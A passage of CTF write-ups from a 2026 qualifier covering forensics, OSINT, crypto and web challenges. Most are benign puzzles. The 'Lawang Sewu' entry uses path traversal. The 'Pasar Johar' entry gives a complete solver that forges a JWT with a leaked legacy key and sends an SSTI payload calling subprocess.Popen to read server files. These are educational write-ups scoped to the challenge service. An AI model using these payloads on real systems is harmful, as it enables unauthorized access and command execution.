74c32387760628b6ec0dcdfc25bf0dc0ea94879a82b5916e0ef2169d40f08b90  -
```

## Flag

```text
CF2{kampung_pelangi_74c32387760628b6ec0dcdfc}
```

---

---
title: "Kota Lama"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: forensics
difficulty: medium
points: 100
flag_format: "CF2{kota_lama_...}"
author: "Team CF26-FDD02A8E7756"
---

# Kota Lama

## Summary

Three image files were extracted from an archive. The chain of custody (`chain-of-custody.csv`) reveals which file is the genuine original camera capture; the other two files are either a derived copy or an independent scan carrying decoy LSB messages.

## Solution

### Step 1: Follow the Chain of Custody

`chain-of-custody.csv` records three operations: `camera_ingest` produced **capture-101.png** (empty input hash because it is its own source — this is the original), `resize_and_reencode` produced **capture-102.png** with an `input_sha256` matching `capture-101`'s hash (making it a legitimate derivative, not the original), and `independent_scan` produced **capture-103.png** with no `input_sha256` at all (not derived from `capture-101` — a separate scan, likely a decoy).

### Step 2: Extract LSB Only from capture-101.png

Read the least significant bit of each R, G, B channel sequentially from left to right, top to bottom, MSB-first per byte, stopping at the first NUL byte. `capture-101` yields `KL-ORIGINAL-7F2A`, whereas `capture-102` and `capture-103` yield `KL-PREVIEW-DECOY` and `KL-SCAN-NO-RECORD` respectively — confirming both are decoys.

Run from the `writeup/` directory (with the attachments inside `attachments/`):

```bash
python3 -I solve-kota-lama.py
```

Full script:

```python
"""Solver for Kota Lama (Digital Forensics, CF2026). Requires exiftool
to compare metadata (chain-of-custody signatures) and Pillow
to read PNG pixels."""
import hashlib
import io
import os
import subprocess
import sys
import tempfile
import zipfile

from PIL import Image

ZIP = sys.argv[1] if len(sys.argv) > 1 else "attachments/kota-lama-lampiran.zip"


def lsb_message(png_bytes):
    """Read the least significant bit of R,G,B channels sequentially left->right,
    top->bottom, MSB-first per byte. Stop at the first NUL byte."""
    im = Image.open(io.BytesIO(png_bytes)).convert("RGB")
    w, h = im.size
    px = im.load()
    bits = [c & 1 for y in range(h) for x in range(w) for c in px[x, y]]
    out = bytearray()
    for i in range(0, len(bits) - 7, 8):
        b = 0
        for j in range(8):
            b = (b << 1) | bits[i + j]
        if b == 0:
            break
        out.append(b)
    return bytes(out)


with zipfile.ZipFile(ZIP) as z:
    custody = z.read("chain-of-custody.csv").decode("utf-8")
    captures = {
        name: z.read(name)
        for name in z.namelist()
        if name.startswith("capture-") and name.endswith(".png")
    }

# 1. Chain of custody: capture-101 is the original camera ingest. capture-102 is a
#    resized+reencoded preview whose input_sha256 matches capture-101's hash
#    -- legitimate derivative. capture-103 (independent_scan) has no
#    input_sha256 -- not derived from capture-101, so not an original copy.
print("--- chain-of-custody.csv ---")
print(custody)

with tempfile.TemporaryDirectory() as tmp:
    for name, data in captures.items():
        path = os.path.join(tmp, name)
        with open(path, "wb") as fh:
            fh.write(data)
        h = hashlib.sha256(data).hexdigest()
        print(name, "sha256:", h)

original_hash = hashlib.sha256(captures["capture-101.png"]).hexdigest()
assert f"camera_ingest,{original_hash}," in custody.replace(" ", "")
print("capture-101.png dikonfirmasi sebagai ORIGINAL (camera_ingest).")

# 2. Extract LSB from the original file only.
pesan = lsb_message(captures["capture-101.png"])
print("pesan (capture-101, asli):", pesan)
print("pesan (capture-102, turunan/decoy):", lsb_message(captures["capture-102.png"]))
print("pesan (capture-103, scan independen/decoy):", lsb_message(captures["capture-103.png"]))

flag = "CF2{kota_lama_" + hashlib.sha256(pesan).hexdigest()[:24] + "}"
print("flag:", flag)
```

Output:

```
capture-101.png dikonfirmasi sebagai ORIGINAL (camera_ingest).
pesan (capture-101, asli): b'KL-ORIGINAL-7F2A'
pesan (capture-102, turunan/decoy): b'KL-PREVIEW-DECOY'
pesan (capture-103, scan independen/decoy): b'KL-SCAN-NO-RECORD'
flag: CF2{kota_lama_0b4f827d6420e7b43df1fa64}
```

## Flag

```
CF2{kota_lama_0b4f827d6420e7b43df1fa64}
```

---

---
title: "Kucingan"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: osint
difficulty: easy
points: 125
flag_format: "CF2{osint_kucingan_<first 24 hex chars of SHA256(text)>}"
author: "Team CF26-FDD02A8E7756"
---

# Kucingan

## Summary

From the EXIF metadata in `gerobak.jpg`, the photo was taken on **`2026-10-12`** (`Modify Date: 2026:10:12 00:05:00` WIB) at coordinates **`(-6.9675, 110.4169444)`**. In `gerai.csv`, stall `K040`, which sits at that exact spot, is no longer active (`until_date_exclusive = 2026-10-11`). The active stall (`2026-10-01 <= 2026-10-12 < 2026-11-01`) closest to the photo location is **`K011`** (`-6.9674600, 110.4169844`, differing by only `0.00004` degrees or ~6.2 meters) operated by **`A11`**. The string `K011|A11|2026-10-12` yields a SHA-256 hash whose first 24 characters are `304acad5fac477f4232a955e`.

## Solution

### Step 1: Read `kebijakan.txt` and Extract EXIF Data from `gerobak.jpg`

We check the policy rules in `kebijakan.txt` (requiring WGS84 coordinates, an active stall on the photo date over `[from_date, until_date_exclusive)`, and the closest geodesic distance) and extract the decimal timestamp and GPS coordinates from `gerobak.jpg` using `exiftool`:

```bash
$ cat kebijakan.txt
Koordinat gerai berupa WGS84. Pilih gerai aktif pada tanggal foto, lalu jarak geodesik terdekat. Interval tanggal [from_date, until_date_exclusive). Operator dapat berganti. Semua lokasi dan operator merupakan simulasi.

$ exiftool -n -ModifyDate -GPSLatitude -GPSLongitude gerobak.jpg
Modify Date                     : 2026:10:12 00:05:00
GPS Latitude                    : -6.9675
GPS Longitude                   : 110.416944444444
```

From the EXIF metadata we obtain:
- Photo date (WIB): **`2026-10-12`**
- Photo coordinates: **`(-6.9675000, 110.4169444)`**

### Step 2: Locate the Nearest Active Stall in `gerai.csv`

We filter rows in `gerai.csv` near latitude `-6.967`:

```bash
$ grep ",-6\.967" gerai.csv
K011,-6.9674600,110.4169844,2026-10-01,2026-11-01,A11
K025,-6.9670000,110.4160000,2026-10-05,2026-10-11,A25
K027,-6.9673500,110.4170944,2026-10-01,2026-11-01,A27
K028,-6.9677000,110.4166000,2026-09-28,2026-10-25,A28
K040,-6.9675000,110.4169444,2026-10-01,2026-10-11,A40
```

Checking the validity window `[from_date, until_date_exclusive)` on **`2026-10-12`** and distance to `(-6.9675000, 110.4169444)`:
- `K040` (`-6.9675000, 110.4169444`): **Inactive** because `until_date_exclusive` is `2026-10-11`.
- `K025` (`-6.9670000, 110.4160000`): **Inactive** because `until_date_exclusive` is `2026-10-11`.
- **`K011`** (`-6.9674600, 110.4169844`): **Active** (`2026-10-01` through `2026-11-01`), operator **`A11`**, with the smallest coordinate delta ($\Delta\text{lat} = 0.00004^\circ$, $\Delta\text{lon} = 0.00004^\circ \approx 6.2\text{ m}$).
- `K027` (`-6.9673500, 110.4170944`): Active, but farther away ($\Delta\text{lat} = 0.00015^\circ$, $\Delta\text{lon} = 0.00015^\circ \approx 23.5\text{ m}$).
- `K028` (`-6.9677000, 110.4166000`): Active, but farther away ($\Delta\text{lat} = -0.00020^\circ$, $\Delta\text{lon} = -0.00034^\circ \approx 44.2\text{ m}$).

Therefore, the canonical answer in `ID_GERAI|OPERATOR|YYYY-MM-DD` format is:
```text
K011|A11|2026-10-12
```

### Step 3: Compute the SHA-256 Flag Hash

We compute the SHA-256 hash of `K011|A11|2026-10-12` without a trailing newline:

```bash
$ printf "K011|A11|2026-10-12" | sha256sum
304acad5fac477f4232a955ee61031e193132e3547314ef51f71e6cb74100851  -
```

## Flag

```text
CF2{osint_kucingan_304acad5fac477f4232a955e}
```

---

---
title: "Lawang Sewu"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: web
difficulty: easy
points: 100
flag_format: "CF2{web_lawang_sewu_...} (returned directly by the service)"
author: "Team CF26-FDD02A8E7756"
---

# Lawang Sewu

## Challenge Description

> The archive portal displays documents via the `page` parameter. Inspect how the application loads its configuration file and locate the proof document stored in a non-public directory.
>
> Challenge URL: `http://103.196.155.224:8101`  
> Answer format: full flag `CF2{...}`. Testing is permitted only against this challenge service.

---

## Solution Overview

1. **Link Inspection & Single-Level Path Traversal (`/arsip?page=../config.ini`):** The archive portal's main page lists public documents (`/arsip?page=sejarah.txt`, etc.) along with a link pointing to `/arsip?page=../config.ini`. Testing reveals that the server blocks multi-level traversal (`../../`), but permits single-level traversal (`../`) out of the `public/` directory.
2. **Reading the Private File (`/arsip?page=../private/receipt.txt`):** `config.ini` discloses that an internal proof document named `receipt.txt` is stored in a sibling directory called `private`. Requesting `page=../private/receipt.txt` (still using only one `../` level) returns the flag directly.

---

## Step-by-Step Walkthrough

### Step 1: Reading `config.ini` via Single-Level Traversal

Opening `http://103.196.155.224:8101` presents document links served through `/arsip?page=`. One of the links directly visible on the main page points to `page=../config.ini`.

When we attempt deeper path traversal such as `page=../../etc/passwd`, the server rejects the request because it limits the number of `..` segments. However, since `../config.ini` only climbs one directory level above the public document root (`public/`), the request succeeds and reveals the application's internal configuration:

```ini
[arsip]
direktori_publik = public
direktori_pribadi = private
berkas_bukti = receipt.txt
```

### Step 2: Accessing `../private/receipt.txt`

From `config.ini`, we learn the server-side directory layout:
- Regular documents are served from `public/<page>`
- The `private/` directory sits as a sibling alongside `public/`
- The target proof file is named `receipt.txt` inside `private/`

Because traversing from `public/` to `private/receipt.txt` only requires climbing one level (`../private/receipt.txt`), the anti-traversal filter allows the request through.

![Steps 1 & 2 - Reading config.ini and Extracting the Lawang Sewu Flag](screenshots/lawang_sewu_step1_terminal_solver.png)

---

## Automated Solver Script (`solve-lawang-sewu.py`)

```bash
python3 -I solve-lawang-sewu.py
```

```python
"""Solver for Lawang Sewu (Web Security, CF2026).
Target: http://103.196.155.224:8101 (official challenge service; sole authorized target).
Uses standard library only."""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://103.196.155.224:8101"


def get(page):
    q = urllib.parse.urlencode({"page": page})
    return urllib.request.urlopen(f"{BASE}/arsip?{q}", timeout=10).read().decode()


# 1. Path traversal: the main page already references "../config.ini" as the
#    "Konfigurasi arsip" document -- one traversal level is accepted, while two levels
#    ("../../...") are rejected by the server.
config = get("../config.ini")
print("--- config.ini ---")
print(config)

# 2. config.ini leaks the internal filename (receipt.txt) in the "private"
#    directory, which is a sibling of the public directory containing page=sejarah.txt
#    etc. Traverse the same single level into that private directory.
flag = get("../private/receipt.txt").strip()
print("flag:", flag)
```

Execution output:

```text
--- config.ini ---
[arsip]
direktori_pribadi = private
...
flag: CF2{web_lawang_sewu_e4710b37cd0f26958ead}
```

---

## Flag

```text
CF2{web_lawang_sewu_e4710b37cd0f26958ead}
```

---

---
title: "Lumpia"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: cryptography
difficulty: easy
points: 250
flag_format: "CF2{crypto_lumpia_...}"
author: "Team CF26-FDD02A8E7756"
---
# Lumpia

## Summary

Every transaction record in `transactions.json` is encrypted using a repeating XOR operation with a fixed 16-byte mask whose offset is always reset to zero at the start of each transaction (`release-note.txt`). Because the first 16 bytes of plaintext for transaction `L-001` leaked through a printer spool fragment (`LUMPIA-ORDER-V3:` in `spool-recovery.json`), we can directly XOR the first 16 bytes of `L-001`'s ciphertext with the string `LUMPIA-ORDER-V3:` to recover the full 16-byte mask, then use it to decrypt transaction `L-002`'s payload.

## Solution

### Step 1: Inspect Implementation Notes & Transaction Data

We examine the contents of the three files inside the attachment archive (`release-note.txt`, `spool-recovery.json`, and `transactions.json`):

```bash
$ cat release-note.txt
Legacy wire format: XOR per-byte, secret 16-byte repeated mask, offset direset setiap record. Tidak ada salt per transaksi. Catatan ini menjelaskan implementasi, bukan nilai secret.

$ cat spool-recovery.json
{
  "message_id": "L-001",
  "plaintext_prefix": "LUMPIA-ORDER-V3:",
  "source": "printer spool recover; prefix exactly 16 ASCII bytes"
}

$ cat transactions.json
[
  {
    "id": "L-001",
    "ciphertext_hex": "cad02fd0dbd2517592c115d1a37498fbb6b552b8a6a2474aaff724eae14c96f2bdf103e2fef6410af7"
  },
  {
    "id": "L-002",
    "ciphertext_hex": "c5c350fbf1e1054ab4ea0feffb4fdba8e7da52e6f0a04908f8e766bbeb4498a0b7e601b5aaaa01"
  },
  {
    "id": "L-003",
    "ciphertext_hex": "cad02fd0dbd2517592c115d1a37498fbb6b552b8a6a1474aaff724eae14c96f0bdf103e2fef6410bf1"
  }
]
```

From these three files, it is clear that:
- The XOR mask length is **16 bytes** and repeats from index `0` for every transaction without any salt (confirmed by the first 16 bytes of `L-001` and `L-003` both equaling `cad02fd0dbd2517592c115d1a37498fb`).
- The first 16 bytes of `L-001`'s plaintext are `LUMPIA-ORDER-V3:` (exactly 16 ASCII characters).

### Step 2: Recover the 16-Byte Mask & Decrypt `L-002`

Since $\text{Ciphertext}_{L\text{-}001}[0..15] = \text{Plaintext}_{L\text{-}001}[0..15] \oplus \text{Mask}[0..15]$, all 16 bytes of `Mask` are obtained directly by XORing the first 16 bytes of `L-001`'s ciphertext (`cad02fd0dbd2517592c115d1a37498fb`) with `LUMPIA-ORDER-V3:`:

```bash
$ printf "LUMPIA-ORDER-V3:" | xxd -p
4c554d5049412d4f524445522d56333a
```

We compute the 16-byte `Mask` value and then use it to decrypt `L-002`:

```bash
$ python3 -c "
c1 = bytes.fromhex('cad02fd0dbd2517592c115d1a37498fb')
p1 = b'LUMPIA-ORDER-V3:'
mask = bytes(a ^ b for a, b in zip(c1, p1))
print('Mask (16B):', mask.hex())

c2 = bytes.fromhex('c5c350fbf1e1054ab4ea0feffb4fdba8e7da52e6f0a04908f8e766bbeb4498a0b7e601b5aaaa01')
print('L-002     :', bytes(c ^ mask[i % 16] for i, c in enumerate(c2)).decode())
"
Mask (16B): 8685628092937c3ac08550838e22abc1
L-002     : CF2{crypto_lumpia_0fb3528b68ef3a1cc589}
```

## Flag

```text
CF2{crypto_lumpia_0fb3528b68ef3a1cc589}
```

---

---
title: "Pantai Marina"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: osint
difficulty: easy
points: 150
flag_format: "CF2{osint_pantai_marina_<first 24 characters of SHA256(that text)>}"
author: "Team CF26-FDD02A8E7756"
---

# Pantai Marina

## Summary

From `post.txt` and `rules.txt`, passenger `@dimas_senja` has customer ID **`PX-883`** and boarded the last vessel that actually sailed (**`SAILED`**) on `2026-10-12` before the report closed at `18:00 WIB`. In `trip-status.csv`, the last trip on `2026-10-12` with status `SAILED` is **`TR-702`** (`17:15 WIB`; whereas `TR-701` at `17:30` is `CANCELLED` and `TR-703` at `17:45` is only `SCHEDULED`). From `manifest-versions.csv`, the final revision for `TR-702` and `PX-883` before `18:00 WIB` is ticket **`0926`** with status **`boarded`**. The string `TR-702|0926|boarded` yields the first 24 SHA-256 characters `1e6a2bc634e8564f0b4f4549`.

## Solution

### Step 1: Read `post.txt` and `rules.txt`

We inspect the customer account details in `post.txt` and the sailing status and manifest rules in `rules.txt`:

```bash
$ cat post.txt
@dimas_senja: pulang dengan kapal terakhir yang jadi berlayar, 12 Oktober 2026. Receipt akun pelanggan PX-883.

$ cat rules.txt
Status SAILED berarti benar-benar berlayar; SCHEDULED belum menjadi bukti berlayar. Manifes append-only: untuk tiap trip+passenger, gunakan versi terakhir pada/before waktu penutupan laporan. State booked belum membuktikan boarded. Semua waktu berzona WIB.
```

From this, we know the passenger ID is **`PX-883`** and the report closing cutoff is **`2026-10-12T18:00:00+07:00`**.

### Step 2: Find the Last Vessel with Status `SAILED` on `2026-10-12`

We sort the departure schedule for `2026-10-12` in `trip-status.csv` and examine the latest evening trips:

```bash
$ grep ",2026-10-12," trip-status.csv | sort -t, -k3 | tail -n 8
TR-118,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-128,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-138,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-148,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-158,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-702,2026-10-12,17:15,SAILED,2026-10-12T17:20:00+07:00
TR-701,2026-10-12,17:30,CANCELLED,2026-10-12T17:10:00+07:00
TR-703,2026-10-12,17:45,SCHEDULED,2026-10-12T17:00:00+07:00
```

According to `rules.txt`:
- `TR-703` (`17:45`) is `SCHEDULED` (not proof of actual sailing).
- `TR-701` (`17:30`) is `CANCELLED`.
- **`TR-702`** (`17:15`) is **`SAILED`** (updated at `17:20:00+07:00`, before the `18:00:00+07:00` report cutoff).

Therefore, the target trip is **`TRIP = TR-702`**.

### Step 3: Check the Latest Manifest Entry for `TR-702` and `PX-883`

We filter `manifest-versions.csv` for trip `TR-702` and passenger `PX-883`:

```bash
$ grep "^TR-702,PX-883" manifest-versions.csv
TR-702,PX-883,0926,2026-10-12T17:18:00+07:00,boarded
TR-702,PX-883,0915,2026-10-12T16:00:00+07:00,booked
```

The latest version prior to `18:00:00+07:00` is the `17:18:00+07:00` entry with ticket number **`0926`** and status **`boarded`**.

Thus, the canonical answer in `TRIP|TICKET|STATE` format is:
```text
TR-702|0926|boarded
```

### Step 4: Compute the Flag SHA-256 Hash

We compute the SHA-256 digest of `TR-702|0926|boarded` without a trailing newline:

```bash
$ printf "TR-702|0926|boarded" | sha256sum
1e6a2bc634e8564f0b4f4549d2a20ef73a8b8c0284086f16d476c019800a803b  -
```

## Flag

```text
CF2{osint_pantai_marina_1e6a2bc634e8564f0b4f4549}
```

---

---
title: "Pasar Johar"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: web
difficulty: hard
points: 500
flag_format: "CF2{web_pasar_johar_...} (returned directly by the service)"
author: "Team CF26-FDD02A8E7756"
---

# Pasar Johar

## Challenge Description

> A buyer account was able to unlock merchant functionality and export an internal report. Identify the vulnerability chain that made this possible.
>
> Challenge access: `http://103.196.155.224:8103`  
> Answer format: full flag `CF2{...}`. Testing scope is restricted solely to this challenge service.

---

## Solution Overview

1. **Reconnaissance & Source Map Leak (`/static/app.js.map`):** While inspecting static assets on the `/login` page, `/static/app.js` references the sourcemap `/static/app.js.map`. Inside its `sourcesContent` field, `src/config/legacy.js` leaks a transitional HMAC JWT key configuration (`kid: johar-legacy-01` along with its `secret`) that is still accepted by the backend verifier.
2. **Privilege Escalation via JWT `kid` Key Selection (`buyer` -> `merchant`):** Logging in with the demo buyer credentials (`pembeli01` / `johar-demo`) returns a JWT with header `kid: johar-current-01` and claim `"role": "buyer"`. Although the secret for `johar-current-01` is unknown, the backend accepts every `kid` registered in its internal keyring. We forge a new token with `"role": "merchant"`, change the header to `"kid": "johar-legacy-01"`, and sign it using the leaked legacy secret.
3. **Server-Side Template Injection (SSTI) on `/merchant/preview`:** The `/merchant` dashboard discloses the path to the internal cash report (`/srv/johar/internal/laporan-final.txt`) as well as a template preview feature at `/merchant/preview?template=`. The `template` parameter evaluates Python expressions inside `{{ ... }}` blocks. By traversing Python's object hierarchy (`''.__class__.__mro__[1].__subclasses__()`) and filtering for the `Popen` class by name, we read `/srv/johar/internal/laporan-final.txt` to retrieve the flag.

---

## Step-by-Step Walkthrough

### Step 1: Initial Enumeration & Discovering the Leak in `/static/app.js.map`

Opening the service at `http://103.196.155.224:8103/login` displays a login form alongside demo buyer credentials (`pembeli01` / `johar-demo`). Before logging in, we inspect the HTML source and the Network tab in Developer Tools to examine the static assets loaded by the page.

The page loads `/static/app.js`. Checking the end of `/static/app.js` reveals a sourcemap directive: `//# sourceMappingURL=/static/app.js.map`.

```bash
curl -s http://103.196.155.224:8103/static/app.js.map | jq .
```

Downloading and parsing `/static/app.js.map` shows that the JSON object retains the `sourcesContent` array containing the original pre-bundle source files. At index 1 (`src/config/legacy.js`), there is a developer comment and legacy JWT key constants:

```javascript
// Konfigurasi lama masa transisi (masih diterima verifikator JWT)
export const legacyJwt = {
  kid: johar-legacy-01
  secret: b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd
};
```

![Step 1 - Login Inspection and Source Map Leak](screenshots/johar_step1_browser_sourcemap.png)

From this finding, we obtain two critical pieces of information:
- Legacy Key ID: `johar-legacy-01`
- HMAC Secret: `b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd`

---

### Step 2: Buyer Account Login & Privilege Escalation via JWT `kid`

Next, we log in to `/login` using the demo buyer account `pembeli01` and password `johar-demo`:

```bash
curl -s -X POST http://103.196.155.224:8103/login \
  -d "username=pembeli01&password=johar-demo"
```

The server returns a JWT inside a `<pre>` element. After Base64URL-decoding the header and payload, its structure looks like this:

- **Header:** `{"alg":"HS256","kid":"johar-current-01","typ":"JWT"}`
- **Payload:** `{"sub":"pembeli01","role":"buyer"}`

If this buyer token is sent directly to `/merchant` in the `Authorization: Bearer <token>` header, the server denies access with `HTTP 403 Forbidden` because the endpoint requires the `role` claim to be `merchant`.

Because we do not know the secret for `johar-current-01`, we cannot modify the payload under that `kid`. However, as noted in `legacy.js`, the server-side JWT verifier still supports multi-key lookup based on the token header's `kid` value. Therefore, we can:
1. Change `kid` in the header to `johar-legacy-01`.
2. Change `role` in the payload to `merchant`.
3. Re-sign the token (`HMAC-SHA256`) using the leaked secret `b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd`.

![Step 2 - Decoding Buyer Token and Forging Merchant JWT](screenshots/johar_step2_terminal_jwt_forge.png)

When the forged token is sent to `GET /merchant`, the server accepts the signature and renders the **Dasbor Pedagang Pasar Johar** (Pasar Johar Merchant Dashboard). This dashboard exposes the next two crucial clues:
1. A merchant template preview feature at `/merchant/preview?template=...`
2. A note indicating the internal report path on the server: `/srv/johar/internal/laporan-final.txt`

---

### Step 3: Exploiting SSTI on `/merchant/preview` to Read the Internal Report

The next phase tests how the `template` parameter on `/merchant/preview` is evaluated by the backend.

Sending the test input `{{ 7*7 }}` returns `49`. However, attempting standard Jinja2 statement tags such as `{% print(7*7) %}` or implicit context objects like `{{ self }}` / `{{ config }}` fails. This indicates that the backend uses a custom template evaluator that runs expressions inside `{{ ... }}` as Python `eval`, with no direct builtin globals exposed, yet permitting dunder attribute access (`__class__`, `__mro__`, `__subclasses__`) on Python literal objects.

To execute a command that reads `/srv/johar/internal/laporan-final.txt`, we walk up from the string literal `''` to the base `object` class (`''.__class__.__mro__[1]`), then retrieve all subclasses loaded in memory via `__subclasses__()`.

One technical detail observed during manual testing: the ordering of elements inside `__subclasses__()` shifts across requests (because the application runs across multiple workers whose module import order is not identical). Relying on a static index like `__subclasses__()[245]` frequently hits the wrong class. The cleanest, deterministic approach is to filter for `subprocess.Popen` directly using a list comprehension in a single expression:

```python
{{ [c for c in ''.__class__.__mro__[1].__subclasses__() if c.__name__=='Popen'][0](['cat','/srv/johar/internal/laporan-final.txt'],stdout=-1).communicate() }}
```

![Step 3 - Exploiting SSTI on the Merchant Preview Endpoint](screenshots/johar_step3_browser_merchant_ssti.png)

Once the request is sent with `Authorization: Bearer <forged_jwt>`, `Popen` executes `cat /srv/johar/internal/laporan-final.txt` and returns the `(stdout, stderr)` tuple containing the flag:

```text
(b'CF2{web_pasar_johar_4013c0f749b871c9635a}\n', b'')
```

---

## Automated Solver Script (`solve-pasar-johar.py`)

The entire exploit chain above can be reproduced automatically from start to flag using only the Python standard library:

```bash
python3 -I solve-pasar-johar.py
```

```python
"""Solver for Pasar Johar (Web Security, CF2026).
Target: http://103.196.155.224:8103 (official challenge service; sole authorized target).
Uses only the Python standard library."""
import base64
import hashlib
import hmac
import json
import re
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://103.196.155.224:8103"


def get(path, headers=None):
    req = urllib.request.Request(BASE + path, headers=headers or {})
    return urllib.request.urlopen(req, timeout=10).read().decode("utf-8", errors="replace")


def post(path, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=body, method="POST")
    return urllib.request.urlopen(req, timeout=10).read().decode("utf-8", errors="replace")


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


# 1. Sourcemap leak: /static/app.js.map contains sourcesContent for config/legacy.js,
#    exposing the legacy JWT key (kid: johar-legacy-01) still accepted by the verifier.
srcmap = json.loads(get("/static/app.js.map"))
legacy_src = srcmap["sourcesContent"][1]
secret = re.search(r"secret:\s*(\S+)", legacy_src).group(1)
kid = re.search(r"kid:\s*(\S+)", legacy_src).group(1)
print("legacy kid:", kid, "secret:", secret)

# 2. Legitimate login as buyer (demo credentials shown on /login) -> obtain original JWT.
login_html = post("/login", {"username": "pembeli01", "password": "johar-demo"})
asli_token = re.search(r"<pre>(.*?)</pre>", login_html).group(1)
h_b64, p_b64, _ = asli_token.split(".")
payload_asli = json.loads(base64.urlsafe_b64decode(p_b64 + "=="))
print("token asli (buyer):", payload_asli)

# 3. JWT key confusion: forge a new token with role merchant, but sign it
#    using the leaked LEGACY key instead of the unknown johar-current-01 key.
header = {"alg": "HS256", "kid": kid, "typ": "JWT"}
payload = {"sub": payload_asli["sub"], "role": "merchant"}
h = b64url(json.dumps(header, separators=(",", ":")).encode())
p = b64url(json.dumps(payload, separators=(",", ":")).encode())
sig = b64url(hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())
forged = f"{h}.{p}.{sig}"

auth = {"Authorization": f"Bearer {forged}"}
dasbor = get("/merchant", headers=auth)
print("--- dasbor merchant (akses tak sah) ---")
print(dasbor)

laporan_path = re.search(r"tersimpan di:\s*(\S+)", dasbor).group(1)

# 4. SSTI on /merchant/preview?template=: engine evaluates pure Python expressions
#    (not full Jinja2 -- no {% %}, no implicit globals, but full dunder access).
#    __subclasses__() ordering is unstable across requests (likely different worker
#    processes), so filter by class name in a single expression rather than by index.
payload_ssti = (
    "{{ [c for c in ''.__class__.__mro__[1].__subclasses__() "
    f"if c.__name__=='Popen'][0](['cat','{laporan_path}'],stdout=-1).communicate() }}}}"
)
q = urllib.parse.urlencode({"template": payload_ssti})
hasil = get(f"/merchant/preview?{q}", headers=auth)
print("hasil SSTI:", hasil)

flag = re.search(r"CF2\{[^}]*\}", hasil).group(0)
print("flag:", flag)
```

![Step 4 - Pasar Johar Solver Execution Output](screenshots/johar_step4_terminal_solver.png)

Execution output:

```text
legacy kid: johar-legacy-01  secret: b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd
token asli (buyer): {'sub': 'pembeli01', 'role': 'buyer'}
hasil SSTI: (b'CF2{web_pasar_johar_4013c0f749b871c9635a}\n', b'')
flag: CF2{web_pasar_johar_4013c0f749b871c9635a}
```

---

## Flag

```text
CF2{web_pasar_johar_4013c0f749b871c9635a}
```

---

---
title: "Sam Poo Kong"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: forensics
difficulty: medium
points: 250
flag_format: "CF2{for_sam_poo_kong_...} (the recovered object is the flag itself)"
author: "Team CF26-FDD02A8E7756"
---

# Sam Poo Kong

## Summary

Five object fragment positions were interleaved with fragments from two other transfers over the same channel. Every fragment passes its transport checksum (CRC32), so the checksum is not a distinguishing signal—the true object identity is determined by the catalogue's SHA-256 digest.

## Solution

### Step 1: Group Fragments by Position

Each position (0–4) has 3 candidates from 3 different transfer IDs ($3^5 = 243$ total combinations).

### Step 2: Brute-Force Match Against the Catalogue `compressed_sha256`

Since all transport CRC32 values are valid (not a distinguishing signal per the challenge notes), the only way to identify the valid combination is to match the SHA-256 hash of the concatenated fragments against `compressed_sha256` in `catalogue.json`. Exactly one of the 243 combinations matches; decompressing the result with zlib directly yields the flag.

Run from the `writeup/` directory (attachments are in `attachments/`):

```bash
python3 -I solve-sam-poo-kong.py
```

Full script:

```python
"""Solver for Sam Poo Kong (Digital Forensics, CF2026). Standard library only."""
import csv
import hashlib
import io
import json
import sys
import tarfile
import zlib
from collections import defaultdict
from itertools import product

TAR = sys.argv[1] if len(sys.argv) > 1 else "attachments/sam-poo-kong-barang-bukti.tar"

with tarfile.open(TAR) as t:
    catalogue = json.loads(t.extractfile("catalogue.json").read())
    rows = list(csv.DictReader(io.TextIOWrapper(t.extractfile("fragments.csv"), encoding="utf-8")))

# Three transfers share the same channel; every fragment passes its transport checksum
# even when some belong to other objects. CRC32 is not a distinguishing signal --
# object identity is determined by compressed_sha256 in the catalogue.
by_pos = defaultdict(list)
for r in rows:
    by_pos[int(r["position"])].append(bytes.fromhex(r["hex"]))

target_hash = catalogue["compressed_sha256"]
n = catalogue["fragments"]

for combo in product(*[by_pos[p] for p in range(n)]):
    blob = b"".join(combo)
    if hashlib.sha256(blob).hexdigest() == target_hash:
        pesan = zlib.decompress(blob)
        print("blob cocok dengan compressed_sha256 katalog, panjang:", len(blob))
        print("objek (setelah zlib):", pesan)
        break
else:
    raise SystemExit("no combination matches compressed_sha256")
```

Output:

```
blob cocok dengan compressed_sha256 katalog, panjang: 50
objek (setelah zlib): b'CF2{for_sam_poo_kong_da00378693800796e12b}'
```

## Flag

```
CF2{for_sam_poo_kong_da00378693800796e12b}
```

---

---
title: "Simpang Lima"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: network
difficulty: easy
points: 100
flag_format: "CF2{simpang_lima_<first 24 hex chars of SHA256(message)>}"
author: "Team CF26-FDD02A8E7756"
---

# Simpang Lima

## Summary

The packet capture (`simpang-lima.pcap`) contains only 16 DNS TXT packets. Based on `dhcp-leases.csv` and `incident.txt`, we simply verify the IP address assigned to **`terminal-TW-204`** (`10.26.5.17`), inspect the DNS TXT responses using `tshark`, select the only complete session (`run-7`, complete from `1/5` through `5/5`), decode its Base64 chunks, and compute the SHA-256 hash directly from the terminal without needing a custom script.

## Solution

### Step 1: Read the Incident Instructions & DHCP Lease Table

